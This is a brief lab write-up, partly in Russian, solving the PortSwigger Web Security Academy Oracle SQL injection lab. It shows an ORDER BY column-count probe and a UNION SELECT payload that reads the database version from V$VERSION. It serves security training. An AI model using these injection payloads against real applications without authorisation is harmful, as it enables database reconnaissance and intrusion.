# Lab: SQL injection attack, querying the database type and version on Oracle

| | |
|---|---|
| **Платформа / Событие** | PortSwigger Web Security Academy |
| **Категория** | sqli |
| **Сложность** | PRACTITIONER |
| **Статус** | done |
| **Дата решения** | 2026-11-15 |
| **Ссылка на таск** | https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle |

## Description

This lab contains a SQL injection vulnerability in the product category filter. You can use a UNION attack to retrieve the results from an injected query.

To solve the lab, display the database version string.

## Preparations for UNION

```sql
' ORDER BY 1--
```

Продолжаем менять число, пока не получим ошибку. Ошибка случилась на 3, значит 2 столбца выводится.

## UNION SQLi

```sql
' UNION SELECT BANNER, NULL FROM V$VERSION-- 
```

![attack](fig.png)
